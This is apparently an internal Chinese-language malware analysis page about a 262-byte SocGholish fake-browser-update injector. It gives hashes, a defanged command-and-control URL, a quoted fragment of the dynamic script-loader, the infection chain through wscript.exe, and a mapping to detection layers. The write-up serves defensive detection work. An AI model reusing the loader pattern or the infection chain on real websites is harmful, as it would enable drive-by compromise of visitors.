---
title: "Web 2026-03 SocGholish（首次入库家族）水坑假浏览器更新注入脚本（262 字节 var ndsx 动态 <script> 劫持链实样）"
type: sample-analysis
track: "高危权限诱导"
platform: "Web"
family: "SocGholish-FakeUpdates"
sha256: "8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b"
first_seen: "2026-03-02"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\8f896f3f0b5f3341\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip"
parent_page: "[APT] Turla水坑劫持政务网站弹出伪造Flash更新提示框诱导安装木马.md"
attack_surface: ["Web-WateringHole-FakeBrowserUpdate", "Windows-WSH-JScript-InitialAccess"]
coercion_mechanisms: ["fake-chrome-edge-urgent-browser-update-overlay"]
evasion_techniques: ["262b-minimal-ndsx-dom-script-injector", "compromised-legitimate-website-subdomain-c2"]
solvable_layers: ["SG", "HSDR", "page-tagger", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# Web 2026-03 SocGholish（首次入库家族）水坑假浏览器更新注入脚本（262 字节 var ndsx 动态 <script> 劫持链实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b` |
| **归档 SHA-256（MalwareBazaar）** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b` |
| **原始文件名 / 类型** | `8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js` / `js`（`262` B） |
| **所属赛道 / 平台 / 家族** | `高危权限诱导` / `Web` / `SocGholish-FakeUpdates` |
| **首次捕获日期 / 情报标签** | `2026-03-02` / `js, socgholish` |
| **本地解包实样路径** | [8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/8f896f3f0b5f3341/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\8f896f3f0b5f3341\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.js`) |
| **本地原始加密归档路径** | [8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\8f896f3f0b5f33413217e9350dba6d4958cc9bdf568902a08d739b43db6f993b.zip`) |
| **挂载父页面** | [[[APT] Turla水坑劫持政务网站弹出伪造Flash更新提示框诱导安装木马]] |

## 2. 实样深度逆向摘要

2026-03-02 实时捕获的 **全库首例 `SocGholish`（FakeUpdates / TA569）真实在野水坑注入实样**（仅 262 字节，`8f896f3f`）。作为全球规模最大的“假浏览器更新”初始访问代理（IAB），攻击者先入侵合法网站（如本例被控域名子域 `editions[.]seattlemysterylovers[.]com`），再向前端页面植入标志性的 **`var ndsx = true; ... v.createElement('script'); o.async=1; o.src='hxxps://editions[.]seattlemysterylovers[.]com/I8l9Jljr...'`** 极简异步加载器，实时向访问者渲染高仿真 Chrome/Edge/Firefox 紧急更新全屏提示页，诱导下载运行恶意 `.js`/`.zip` 进而接入勒索软件生态。

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`js` / `262` 字节
- **提取网络指标（已去活）**：`hxxps://editions[.]seattlemysterylovers[.]com/I8l9JljrHk9H60cUFvxRBFHrRwRLqxNHRq4MU025DklN6wA=`
- 标志性 `var ndsx = true` 极简水坑特征：仅 262 字节无任何本地恶意文案，动态从被黑合法域加载假浏览器更新覆盖层。
- 同日随机高熵路径轮换：同期孪生 `2f9e5ea0` 指向同一主域的不同随机 Base64 路径，实证按访客指纹动态分流防沙箱。

## 4. 真实诱导与攻击链还原

正常用户浏览被入侵的合法新闻/社区网站 -> 触发 `var ndsx = true` 动态注入假“Chrome 浏览器急需安全更新”全屏覆盖页 -> 诱骗下载并双击运行 `Update.js` -> 通过 `wscript.exe` 植入 `SocGholish` 后门并转售勒索团伙。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + page-tagger + 3B-Agent`
- **分层拦截落点与评审支撑**：`page-tagger` 与 `3B-Agent` 针对“非官方浏览器域名却渲染全屏 Chrome/Edge 更新按钮并诱导下载 `.js`/`.zip` 文件”的强视觉欺骗场景直接阻断；`HSDR` 拦截浏览器落地后通过 `wscript.exe` 运行的更新脚本。
